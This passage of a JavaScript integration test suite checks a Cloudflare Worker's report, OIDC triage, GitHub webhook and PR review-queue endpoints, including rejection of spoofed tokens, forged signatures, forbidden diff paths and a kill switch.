      assert(rSub1.status === 202 && rSub1.json?.issue_created === false, `1st subnet must NOT create issue for ${sc}`);

      const rSub1b = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        { Host: SITE_A, "X-Test-Client-IP": `172.16.${k * 2}.99`, "X-Test-Now-Ms": String(baseTs + 2000) },
        baseReport({ step_code: sc }),
      );
      assert(rSub1b.status === 202 && rSub1b.json?.issue_created === false, `Same /24 repeat must NOT create issue for ${sc}`);

      const rSub2 = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        { Host: SITE_A, "X-Test-Client-IP": `172.16.${k * 2 + 1}.10`, "X-Test-Now-Ms": String(baseTs + 3000) },
        baseReport({ step_code: sc }),
      );
      assert(rSub2.status === 202 && rSub2.json?.issue_created === true, `2nd distinct subnet MUST create issue/digest for ${sc}`);
    }
    assert(ghState.issues.length === 4, `Expected 4 issues (3 individual + 1 digest), got ${ghState.issues.length}`);
    assert(ghState.issues[3].title.startsWith("[Auto-Report Digest]"), `4th issue must be Digest`);
    for (const iss of ghState.issues) {
      assert(!iss.body.includes("NEVER_IN_ISSUE") && !iss.body.includes("MY_SECRET_EXTRA_FIELD_VALUE"), "Enum-only body required");
    }
    recordCase("LAB-11", "2nd distinct subnet creates Issue & 4th daily auto-issue creates Digest (enum-only body)", 202, {}, `issues_created=${ghState.issues.length}, 4th_title="${ghState.issues[3].title}"`);

    // 8. /api/triage OIDC negative & positive checks
    const nowSec = Math.floor(Date.now() / 1000);
    const validClaims = {
      iss: "https://token.actions.githubusercontent.com",
      aud: "issue-api",
      exp: nowSec + 600,
      repository: "dohwanyeo/ci-sandbox-probe",
      ref: "refs/heads/main",
      job_workflow_ref: "dohwanyeo/ci-sandbox-probe/.github/workflows/reply.yml@refs/heads/main",
    };

    const rNoTok = await httpReq(workerPortB, "POST", "/api/triage", { Host: SITE_B, "Content-Type": "application/json" }, { mode: "triage", issue_number: 1 });
    assert(rNoTok.status === 401, "No token must 401");
    recordCase("LAB-12-1", "/api/triage without token -> 401", rNoTok.status, rNoTok.headers, rNoTok.text);

    const oidcNegCases = [
      ["bad_aud", { ...validClaims, aud: "wrong-aud" }],
      ["expired", { ...validClaims, exp: nowSec - 30 }],
      ["bad_repo", { ...validClaims, repository: "attacker/fork", job_workflow_ref: "attacker/fork/.github/workflows/reply.yml@refs/heads/main" }],
      ["bad_ref", { ...validClaims, ref: "refs/pull/9/merge" }],
      ["wf_autofix_on_triage", { ...validClaims, job_workflow_ref: "dohwanyeo/ci-sandbox-probe/.github/workflows/autofix.yml@refs/heads/main" }],
      ["wf_ci", { ...validClaims, job_workflow_ref: "dohwanyeo/ci-sandbox-probe/.github/workflows/ci.yml@refs/heads/main" }],
    ];
    for (const [name, cl] of oidcNegCases) {
      const tok = signMockOidcJwt(cl);
      const r = await httpReq(
        workerPortB,
        "POST",
        "/api/triage",
        { Host: SITE_B, Authorization: `Bearer ${tok}`, "Content-Type": "application/json" },
        { mode: "triage", issue_number: 1 },
      );
      assert(r.status === 401, `Expected 401 for ${name}, got ${r.status}`);
      recordCase(`LAB-12-${name}`, `/api/triage OIDC check '${name}' -> 401`, r.status, r.headers, r.text);
    }

    engineBehavior.mode = "ok_triage";
    const validTok = signMockOidcJwt(validClaims);
    const rTriageOk = await httpReq(
      workerPortB,
      "POST",
      "/api/triage",
      { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
      { mode: "triage", issue_number: 10, form_fields: { symptom: "443 timeout" } },
    );
    assert(rTriageOk.status === 200 && rTriageOk.json?.status === "ok", `Valid OIDC triage failed: ${rTriageOk.text}`);
    assert(!rTriageOk.headers["x-upstream-vendor"] && !rTriageOk.headers["x-ratelimit-upstream"], "Upstream headers MUST NOT leak");
    recordCase("LAB-13", "/api/triage valid OIDC allowed & zero upstream headers leaked", rTriageOk.status, rTriageOk.headers, rTriageOk.text);

    engineBehavior.mode = "ok_judge";
    const rJudgeOk = await httpReq(
      workerPortB,
      "POST",
      "/api/triage",
      { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
      {
        mode: "judge",
        issue_number: 10,
        raw_untrusted_issue_body: "SECRET_ATTACKER_INJECTION_STRING",
        playbook_id: "v2_cloud_firewall_443",
        language: "zh-CN",
        slots: { port: 443 },
        allowed_domains: ["github.com/dohwanyeo/V2Ray"],
        rendered_comment: "Check port 443 in your cloud firewall.",
      },
    );
    assert(rJudgeOk.status === 200 && rJudgeOk.json?.verdict === "pass", `Judge failed: ${rJudgeOk.text}`);
    assert(!engineBehavior.lastUserContent.includes("SECRET_ATTACKER_INJECTION_STRING"), "Judge payload MUST NOT include raw user text");
    recordCase("LAB-14", "/api/triage judge mode isolates rendered_comment from raw user text", rJudgeOk.status, rJudgeOk.headers, rJudgeOk.text);

    engineBehavior.mode = "ok_autofix";
    const autofixTok = signMockOidcJwt({
      ...validClaims,
      job_workflow_ref: "dohwanyeo/ci-sandbox-probe/.github/workflows/autofix.yml@refs/heads/main",
    });
    const rAfOk = await httpReq(
      workerPortB,
      "POST",
      "/api/triage",
      { Host: SITE_B, Authorization: `Bearer ${autofixTok}`, "Content-Type": "application/json" },
      { mode: "autofix_patch", issue_number: 22 },
    );
    assert(rAfOk.status === 200 && rAfOk.json?.status === "ok", `autofix_patch failed: ${rAfOk.text}`);
    recordCase("LAB-15", "/api/triage mode=autofix_patch from autofix.yml -> 200 ok", rAfOk.status, rAfOk.headers, rAfOk.text);

    engineBehavior.mode = "bad_3field_schema";
    const rBadSchema = await httpReq(
      workerPortB,
      "POST",
      "/api/triage",
      { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
      { mode: "triage", issue_number: 11 },
    );
    assert(rBadSchema.status === 200 && rBadSchema.json?.status === "needs_human", `Expected needs_human, got ${rBadSchema.text}`);
    recordCase("LAB-16", "/api/triage extra model field rejected -> needs_human", rBadSchema.status, rBadSchema.headers, rBadSchema.text);

    for (const errMode of ["http_502", "timeout", "bad_http_json"]) {
      engineBehavior.mode = errMode;
      const rUpErr = await httpReq(
        workerPortB,
        "POST",
        "/api/triage",
        { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
        { mode: "triage", issue_number: 12 },
      );
      assert(rUpErr.status === 200 && rUpErr.json?.status === "upstream_error", `Expected upstream_error on ${errMode}, got ${rUpErr.text}`);
      assert(!rUpErr.text.includes("MOCK_UPSTREAM") && !rUpErr.headers["x-upstream-secret-header"], "Zero upstream text/header allowed");
      recordCase(`LAB-17-${errMode}`, `/api/triage upstream ${errMode} normalized to upstream_error`, rUpErr.status, rUpErr.headers, rUpErr.text);
    }

    engineBehavior.mode = "ok_triage";
    for (let c = 8; c <= 300; c++) {
      await new Promise((r) => setTimeout(r, 6));
      const rQ = await httpReq(
        workerPortB,
        "POST",
        "/api/triage",
        { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
        { mode: "triage", issue_number: 1000 + c },
      );
      assert(rQ.json?.status === "ok", `Expected ok on call ${c}, got ${rQ.text}`);
    }
    const r301 = await httpReq(
      workerPortB,
      "POST",
      "/api/triage",
      { Host: SITE_B, Authorization: `Bearer ${validTok}`, "Content-Type": "application/json" },
      { mode: "triage", issue_number: 1301 },
    );
    assert(r301.status === 200 && r301.json?.status === "quota", `Expected quota on 301st call, got ${r301.text}`);
    recordCase("LAB-18", "/api/triage 301st daily call returns status=quota", r301.status, r301.headers, r301.text);

    // 9. /api/gh-webhook & /api/review 3-tier routing (pass / fix / fail)
    function signWebhook(bodyObj) {
      const raw = JSON.stringify(bodyObj);
      const hex = crypto.createHmac("sha256", webhookSecret).update(raw).digest("hex");
      return { raw, sig: `sha256=${hex}` };
    }

    const rBadWh = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": "sha256=deadbeef" },
      "{}",
    );
    assert(rBadWh.status === 401, `Expected 401 on bad webhook signature, got ${rBadWh.status}`);
    recordCase("LAB-19", "/api/gh-webhook wrong HMAC signature -> 401", rBadWh.status, rBadWh.headers, rBadWh.text);

    const whNormal = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: { number: 41, head: { ref: "feat/update-readme", sha: "1111222233334444555566667777888899990000" } },
    });
    const rWhNorm = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whNormal.sig, "Content-Type": "application/json" },
      whNormal.raw,
    );
    assert(rWhNorm.status === 200 && rWhNorm.json?.cto_audit_state === "success", `Expected success for normal PR: ${rWhNorm.text}`);
    recordCase("LAB-20", "/api/gh-webhook non-autofix PR writes cto-audit=success", rWhNorm.status, rWhNorm.headers, rWhNorm.text);

    const prIds = [
      [42, "autofix/issue-42", "aaaa1111bbbb2222cccc3333dddd4444eeee5555"],
      [43, "autofix/issue-43", "bbbb1111cccc2222dddd3333eeee4444ffff5555"],
      [44, "autofix/issue-44", "cccc1111dddd2222eeee3333ffff4444aaaa5555"],
      [46, "autofix/issue-46", "dddd1111eeee2222ffff3333aaaa4444bbbb5555"],
    ];
    const reviewIds = {};
    for (const [num, ref, sha] of prIds) {
      const whAf = signWebhook({
        action: "opened",
        repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
        pull_request: {
          number: num,
          user: { login: "repo-intake-helper[bot]", type: "Bot" },
          head: { ref, sha, repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
        },
      });
      const rAf = await httpReq(
        workerPortB,
        "POST",
        "/api/gh-webhook",
        { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whAf.sig, "Content-Type": "application/json" },
        whAf.raw,
      );
      assert(rAf.status === 200 && rAf.json?.cto_audit_state === "pending" && rAf.json?.review_id, `Expected pending for ${ref}`);
      reviewIds[num] = rAf.json.review_id;
    }
    recordCase("LAB-21", "/api/gh-webhook autofix/* PR writes cto-audit=pending & enqueues in D1 review_queue", 200, {}, JSON.stringify(reviewIds));

    const rRev401 = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: "Bearer wrong_token" });
    assert(rRev401.status === 401, "Expected 401 on wrong /api/review bearer");
    recordCase("LAB-22", "/api/review wrong bearer -> 401", rRev401.status, rRev401.headers, rRev401.text);

    // Path 1: verdict="pass" (#42) -> cto-audit=success, markReady, squash merge, AND auto-reply + auto-close user Issue #42!
    const rPass42 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[42], verdict: "pass", reason: "Clean deterministic patch" },
    );
    assert(rPass42.status === 200 && rPass42.json?.final_status === "merged", `Expected merged on PR #42: ${rPass42.text}`);
    assert(ghState.merges.includes(42) && ghState.closedIssues.includes(42), "PR #42 must merge and auto-close Issue #42");
    recordCase("LAB-23", "/api/review verdict=pass writes cto-audit=success, marks Ready, merges, and auto-closes Issue", rPass42.status, rPass42.headers, rPass42.text);

    // Path 2: verdict="fix" (#46) -> forbidden .github diff rejected with 422, valid diff committed via Bot App token -> Round 2 pass -> merged!
    const badDiff = [
      "--- a/.github/workflows/reply.yml",
      "+++ b/.github/workflows/reply.yml",
      "@@ -1 +1 @@",
      "-name: Reply",
      "+name: Hacked",
    ].join("\n");
    const rFixForbidden = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[46], verdict: "fix", reason: "Attempt forbidden path", diff: badDiff },
    );
    assert(rFixForbidden.status === 422, `Expected 422 on forbidden .github path in fix diff, got ${rFixForbidden.status}`);
    recordCase("LAB-24a", "/api/review verdict=fix rejects forbidden .github/ diff with 422", rFixForbidden.status, rFixForbidden.headers, rFixForbidden.text);

    const validDiff = [
      "--- a/data/models.json",
      "+++ b/data/models.json",
      "@@ -1,5 +1,6 @@",
      " {",
      '   "models": [',
      '-    "RT-AX86U"',
      '+    "RT-AX86U",',
      '+    "RT-AX88U_PRO"',
      "   ]",
      " }",
    ].join("\n");
    const rFix46 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[46], verdict: "fix", reason: "Refined JSON trailing comma", diff: validDiff },
    );
    assert(rFix46.status === 200 && rFix46.json?.fix_rounds === 1 && rFix46.json?.new_head_sha, `Expected fix round 1 commit: ${rFix46.text}`);
    assert(ghState.refUpdates.some((u) => u.branch === "autofix/issue-46"), "Bot App token must fast-forward autofix/issue-46");

    // Round 2 pass on #46 -> merged + Issue #46 closed!
    const rPass46Round2 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[46], verdict: "pass", reason: "Round 2 CI green and verified" },
    );
    assert(rPass46Round2.status === 200 && rPass46Round2.json?.final_status === "merged", `Expected Round 2 merge on #46: ${rPass46Round2.text}`);
    assert(ghState.closedIssues.includes(46), "Issue #46 must auto-close after Round 2 pass");
    recordCase("LAB-24b", "/api/review verdict=fix commits diff via Worker Bot App token -> Round 2 pass merges & closes Issue", rPass46Round2.status, rPass46Round2.headers, rPass46Round2.text);

    // Path 3a: verdict="fail" (#43) -> awaiting_owner (private reason NOT on GitHub, Issue tagged needs-human) -> owner_decision="不过" -> void & closed
    const rFail43 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[43], verdict: "fail", reason: "PRIVATE_HERMES_AUDIT_REASON_DO_NOT_POST_PUBLICLY" },
    );
    assert(rFail43.status === 200 && rFail43.json?.final_status === "awaiting_owner", `Expected awaiting_owner: ${rFail43.text}`);
    assert(!JSON.stringify(ghState.comments).includes("PRIVATE_HERMES_AUDIT_REASON"), "Hermes reason MUST NEVER be posted to GitHub");

    const rVoid43 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[43], owner_decision: "不过" },
    );
    assert(rVoid43.status === 200 && rVoid43.json?.final_status === "voided", `Expected voided: ${rVoid43.text}`);
    assert(ghState.closedPrs.includes(43), "PR #43 must be closed without branch deletion");
    recordCase("LAB-25", "/api/review fail -> owner_decision='不过' closes PR with void label (zero GitHub leak, zero deletion)", rVoid43.status, rVoid43.headers, rVoid43.text);

    // Path 3b: Round 1 fix + Round 2 still fix (#44) -> auto-exhausts 2-round limit -> awaiting_owner -> owner_decision="过" -> merged!
    const rFix44R1 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[44], verdict: "fix", reason: "Round 1 attempt", diff: validDiff },
    );
    assert(rFix44R1.status === 200 && rFix44R1.json?.fix_rounds === 1, "Expected round 1 fix on #44");

    const rFix44R2Exhaust = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[44], verdict: "fix", reason: "Still unsure on round 2", diff: validDiff },
    );
    assert(
      rFix44R2Exhaust.status === 200 && rFix44R2Exhaust.json?.final_status === "awaiting_owner" && rFix44R2Exhaust.json?.escalate_to_owner === true,
      `Expected 2-round cap to escalate to awaiting_owner, got ${rFix44R2Exhaust.text}`,
    );

    const rApprove44 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[44], owner_decision: "过" },
    );
    assert(rApprove44.status === 200 && rApprove44.json?.final_status === "merged", `Expected merged on PR #44: ${rApprove44.text}`);
    recordCase("LAB-26", "/api/review 2-round cap escalates to awaiting_owner -> owner_decision='过' marks Ready, merges & closes Issue", rApprove44.status, rApprove44.headers, rApprove44.text);

    // 10. Kill switch = 1 -> /api/status & /api/gh-webhook stay 200, while /api/report, /api/triage, /api/review return 503; then kill = 0 recovers
    runWranglerCli(["kv", "key", "put", "--binding", "KILL_KV", "--local", "--persist-to", PERSIST_DIR, "kill", "1"]);
    const rStKill = await httpReq(workerPortB, "GET", "/api/status", { Host: SITE_B });
    assert(rStKill.status === 200 && rStKill.json?.kill === true, `Expected kill=true, got ${rStKill.text}`);

    const whKill = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: { number: 45, head: { ref: "feat/under-kill", sha: "9999888877776666555544443333222211110000" } },
    });
    const rWhUnderKill = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whKill.sig, "Content-Type": "application/json" },
      whKill.raw,
    );
    assert(rWhUnderKill.status === 200 && rWhUnderKill.json?.cto_audit_state === "success", "gh-webhook MUST remain 200 when kill=1");

    const rRep503 = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_A }, baseReport());
    const rTri503 = await httpReq(workerPortB, "POST", "/api/triage", { Host: SITE_B }, {});
    const rRev503 = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    assert(rRep503.status === 503 && rTri503.status === 503 && rRev503.status === 503, "Non-exempt routes must return 503 when kill=1");
    recordCase("LAB-27", "kill=1 exempts /api/status & /api/gh-webhook while returning 503 on /api/report, /api/triage, /api/review", 503, {}, "status=200, gh-webhook=200, report/triage/review=503");

    runWranglerCli(["kv", "key", "put", "--binding", "KILL_KV", "--local", "--persist-to", PERSIST_DIR, "kill", "0"]);
    const rStRec = await httpReq(workerPortB, "GET", "/api/status", { Host: SITE_B });
    const rRevRec = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    assert(rStRec.json?.kill === false && rRevRec.status === 200, "kill=0 must immediately restore service");
    recordCase("LAB-28", "kill=0 restores normal 200 responses", rRevRec.status, rRevRec.headers, rStRec.text);

    // =========================================================================
    // 10b. R1 Hardening Tests (P0-c, P0-d, P1-b, S-3, S-4, S-6)
    // =========================================================================
    // P0-c: 2nd owner_decision on already-decided PR #44 returns 409, and owner_decision on pending_hermes PR returns 409!
    const rDoubleDec44 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[44], owner_decision: "过" },
    );
    assert(rDoubleDec44.status === 409, `P0-c: 2nd owner_decision on PR #44 must return 409, got ${rDoubleDec44.status}`);
    recordCase("LAB-29-P0c-repeat", "P0-c: 2nd owner_decision on same review_id rejected with 409", rDoubleDec44.status, rDoubleDec44.headers, rDoubleDec44.text);

    for (const [num, ref, sha] of [
      [47, "autofix/issue-47", "1111aaaa2222bbbb3333cccc4444dddd5555eeee"],
      [48, "autofix/issue-48", "2222aaaa3333bbbb4444cccc5555dddd6666eeee"],
      [49, "autofix/issue-49", "3333aaaa4444bbbb5555cccc6666dddd7777eeee"],
    ]) {
      const wh = signWebhook({
        action: "opened",
        repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
        pull_request: {
          number: num,
          user: { login: "repo-intake-helper[bot]", type: "Bot" },
          head: { ref, sha, repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
        },
      });
      const rW = await httpReq(
        workerPortB,
        "POST",
        "/api/gh-webhook",
        { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh.sig, "Content-Type": "application/json" },
        wh.raw,
      );
      reviewIds[num] = rW.json.review_id;
    }

    const rDecOnPending49 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], owner_decision: "过" },
    );
    assert(rDecOnPending49.status === 409, `P0-c: owner_decision on pending_hermes row must return 409, got ${rDecOnPending49.status}`);
    recordCase("LAB-30-P0c-status", "P0-c: owner_decision on non-awaiting_owner row rejected with 409", rDecOnPending49.status, rDecOnPending49.headers, rDecOnPending49.text);

    // P1-b: Empty check-runs list -> ci_state='running' & verdict='pass' rejected with 409; check-runs 500 -> ci_state='unknown' & verdict='pass' rejected with 409!
    ghState.checkRunsOverrideBySha["3333aaaa4444bbbb5555cccc6666dddd7777eeee"] = [];
    const rPollEmptyCi = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    const item49Empty = (rPollEmptyCi.json?.items || []).find((x) => x.pr_number === 49);
    assert(item49Empty?.ci_state === "running", `P1-b: empty check-runs must report ci_state=running, got ${item49Empty?.ci_state}`);
    const rPassEmptyCi = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], verdict: "pass", reason: "Premature pass while check-runs empty" },
    );
    assert(rPassEmptyCi.status === 409, `P1-b: verdict=pass on empty check-runs must return 409, got ${rPassEmptyCi.status}`);
    recordCase("LAB-31-P1b-empty", "P1-b: empty check-runs reports running and rejects verdict=pass with 409", rPassEmptyCi.status, rPassEmptyCi.headers, rPassEmptyCi.text);

    ghState.checkRunsOverrideBySha["3333aaaa4444bbbb5555cccc6666dddd7777eeee"] = "http_500";
    const rPollErrCi = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    const item49Err = (rPollErrCi.json?.items || []).find((x) => x.pr_number === 49);
    assert(item49Err?.ci_state === "unknown", `P1-b: HTTP 500 check-runs must report ci_state=unknown, got ${item49Err?.ci_state}`);
    const rPassErrCi = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], verdict: "pass", reason: "Pass during GitHub API error" },
    );
    assert(rPassErrCi.status === 409, `P1-b: verdict=pass on ci_state=unknown must return 409, got ${rPassErrCi.status}`);
    delete ghState.checkRunsOverrideBySha["3333aaaa4444bbbb5555cccc6666dddd7777eeee"];
    recordCase("LAB-32-P1b-unknown", "P1-b: check-runs error reports unknown and rejects verdict=pass with 409", rPassErrCi.status, rPassErrCi.headers, rPassErrCi.text);

    // S-3: Unified allowlist rejects README.md, CHANGELOG.md, CITATION.cff, .zenodo.json, and tests/test_suite.py in fix diffs!
    for (const forbiddenTarget of ["README.md", "CHANGELOG.md", "CITATION.cff", ".zenodo.json", "tests/test_suite.py"]) {
      const fDiff = [`--- a/${forbiddenTarget}`, `+++ b/${forbiddenTarget}`, "@@ -1 +1 @@", "-old", "+new"].join("\n");
      const rForb = await httpReq(
        workerPortB,
        "POST",
        "/api/review",
        { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
        { review_id: reviewIds[49], verdict: "fix", reason: "Test S-3 allowlist", diff: fDiff },
      );
      assert(rForb.status === 422, `S-3: ${forbiddenTarget} must be rejected with 422, got ${rForb.status}`);
    }
    recordCase("LAB-33-S3-allowlist", "S-3: fix diff rejects README/CHANGELOG/CITATION/.zenodo/tests paths outside unified allowlist", 422, {}, "all 5 non-allowlist paths rejected with 422");

    // S-4: External synchronize on awaiting_owner PR #49 resets status back to pending_hermes & clears decision while preserving fix_rounds!
    const rFix49 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], verdict: "fix", reason: "Bot fix round 1", diff: validDiff },
    );
    const botFixSha49 = rFix49.json.new_head_sha;
    // Simulate webhook arriving for bot's OWN fix commit -> stays pending_hermes with fix_rounds=1
    const whBotSync = signWebhook({
      action: "synchronize",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: { number: 49, user: { login: "repo-intake-helper[bot]", type: "Bot" }, head: { ref: "autofix/issue-49", sha: botFixSha49, repo: { full_name: "dohwanyeo/ci-sandbox-probe" } } },
    });
    await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whBotSync.sig, "Content-Type": "application/json" },
      whBotSync.raw,
    );
    // Transition #49 to awaiting_owner
    const rFail49 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], verdict: "fail", reason: "Escalate to owner" },
    );
    assert(rFail49.json?.final_status === "awaiting_owner", "PR #49 should be awaiting_owner");
    // Now external push arrives on #49 -> synchronize resets awaiting_owner -> pending_hermes (preserving fix_rounds=1) so stale owner '过' returns 409!
    const extSha49 = "9999aaaa8888bbbb7777cccc6666dddd5555eeee";
    ghState.prs[49].head.sha = extSha49;
    const whExtSync = signWebhook({
      action: "synchronize",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: { number: 49, user: { login: "repo-intake-helper[bot]", type: "Bot" }, head: { ref: "autofix/issue-49", sha: extSha49, repo: { full_name: "dohwanyeo/ci-sandbox-probe" } } },
    });
    await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whExtSync.sig, "Content-Type": "application/json" },
      whExtSync.raw,
    );
    const rStaleOwnerApprove49 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[49], owner_decision: "过" },
    );
    assert(rStaleOwnerApprove49.status === 409, `S-4: owner_decision after external synchronize MUST return 409, got ${rStaleOwnerApprove49.status}`);
    recordCase("LAB-34-S4-sync-reset", "S-4: external synchronize resets awaiting_owner to pending_hermes (preserving fix_rounds=1) & blocks unreviewed owner merge", rStaleOwnerApprove49.status, rStaleOwnerApprove49.headers, rStaleOwnerApprove49.text);

    // P0-d: (a) Dirty PR #47 -> initial pass enters approved_waiting_ci (405), retry_merge sees mergeable_state='dirty' -> immediately merge_blocked_escalated + needs-human + 0 status rewrites!
    await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[47], verdict: "pass", reason: "Pass before dirty check" },
    );
    const statusCountBeforeDirtyRetry = ghState.statuses.length;
    const rRetryDirty47 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[47], action: "retry_merge" },
    );
    assert(
      rRetryDirty47.status === 200 && rRetryDirty47.json?.final_status === "merge_blocked_escalated",
      `P0-d: dirty PR retry_merge must immediately escalate, got ${rRetryDirty47.text}`,
    );
    assert(ghState.statuses.length === statusCountBeforeDirtyRetry, "P0-d: retry_merge MUST NOT rewrite cto-audit=success");
    recordCase("LAB-35-P0d-dirty", "P0-d: retry_merge on dirty PR immediately escalates to needs-human + Feishu queue without rewriting cto-audit", rRetryDirty47.status, rRetryDirty47.headers, rRetryDirty47.text);

    // P0-d: (b) Non-dirty failing merge PR #48 -> caps at 5 retries, 0 cto-audit rewrites, and transitions to merge_blocked_escalated on 5th retry!
    await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[48], verdict: "pass", reason: "Pass before retry cap test" },
    );
    const statusCountBefore48 = ghState.statuses.length;
    let lastRetry48 = null;
    for (let k = 1; k <= 5; k++) {
      lastRetry48 = await httpReq(
        workerPortB,
        "POST",
        "/api/review",
        { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
        { review_id: reviewIds[48], action: "retry_merge" },
      );
    }
    assert(ghState.statuses.length === statusCountBefore48, "P0-d: 5 retry_merge calls MUST write 0 additional cto-audit statuses");
    assert(
      lastRetry48.json?.final_status === "merge_blocked_escalated" && lastRetry48.json?.merge_retry_count === 5,
      `P0-d: 5th failed retry_merge must escalate, got ${lastRetry48.text}`,
    );
    const rRetry6th48 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[48], action: "retry_merge" },
    );
    assert(rRetry6th48.status === 409, `P0-d: 6th retry_merge after escalation must return 409, got ${rRetry6th48.status}`);
    recordCase("LAB-36-P0d-cap5", "P0-d: retry_merge caps at 5 attempts with 0 cto-audit rewrites, escalates on 5th, and rejects 6th with 409", rRetry6th48.status, rRetry6th48.headers, lastRetry48.text);

    // =========================================================================
    // 10c. R2 Hardening Suites (R2-1, R2-2, R2-4, R2-5, R2-6, R2-7, R2-8, R2-9, R2-10, R2-11, R2-12)
    // =========================================================================

    // LAB-38 (R2-1): Fork spoof (head.repo != repository) AND non-bot user spoof with autofix/* branch MUST NOT enter review_queue!
    const whForkSpoof = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 901,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: {
          ref: "autofix/issue-901",
          sha: "901901aaaa2222bbbb3333cccc4444dddd5555ee",
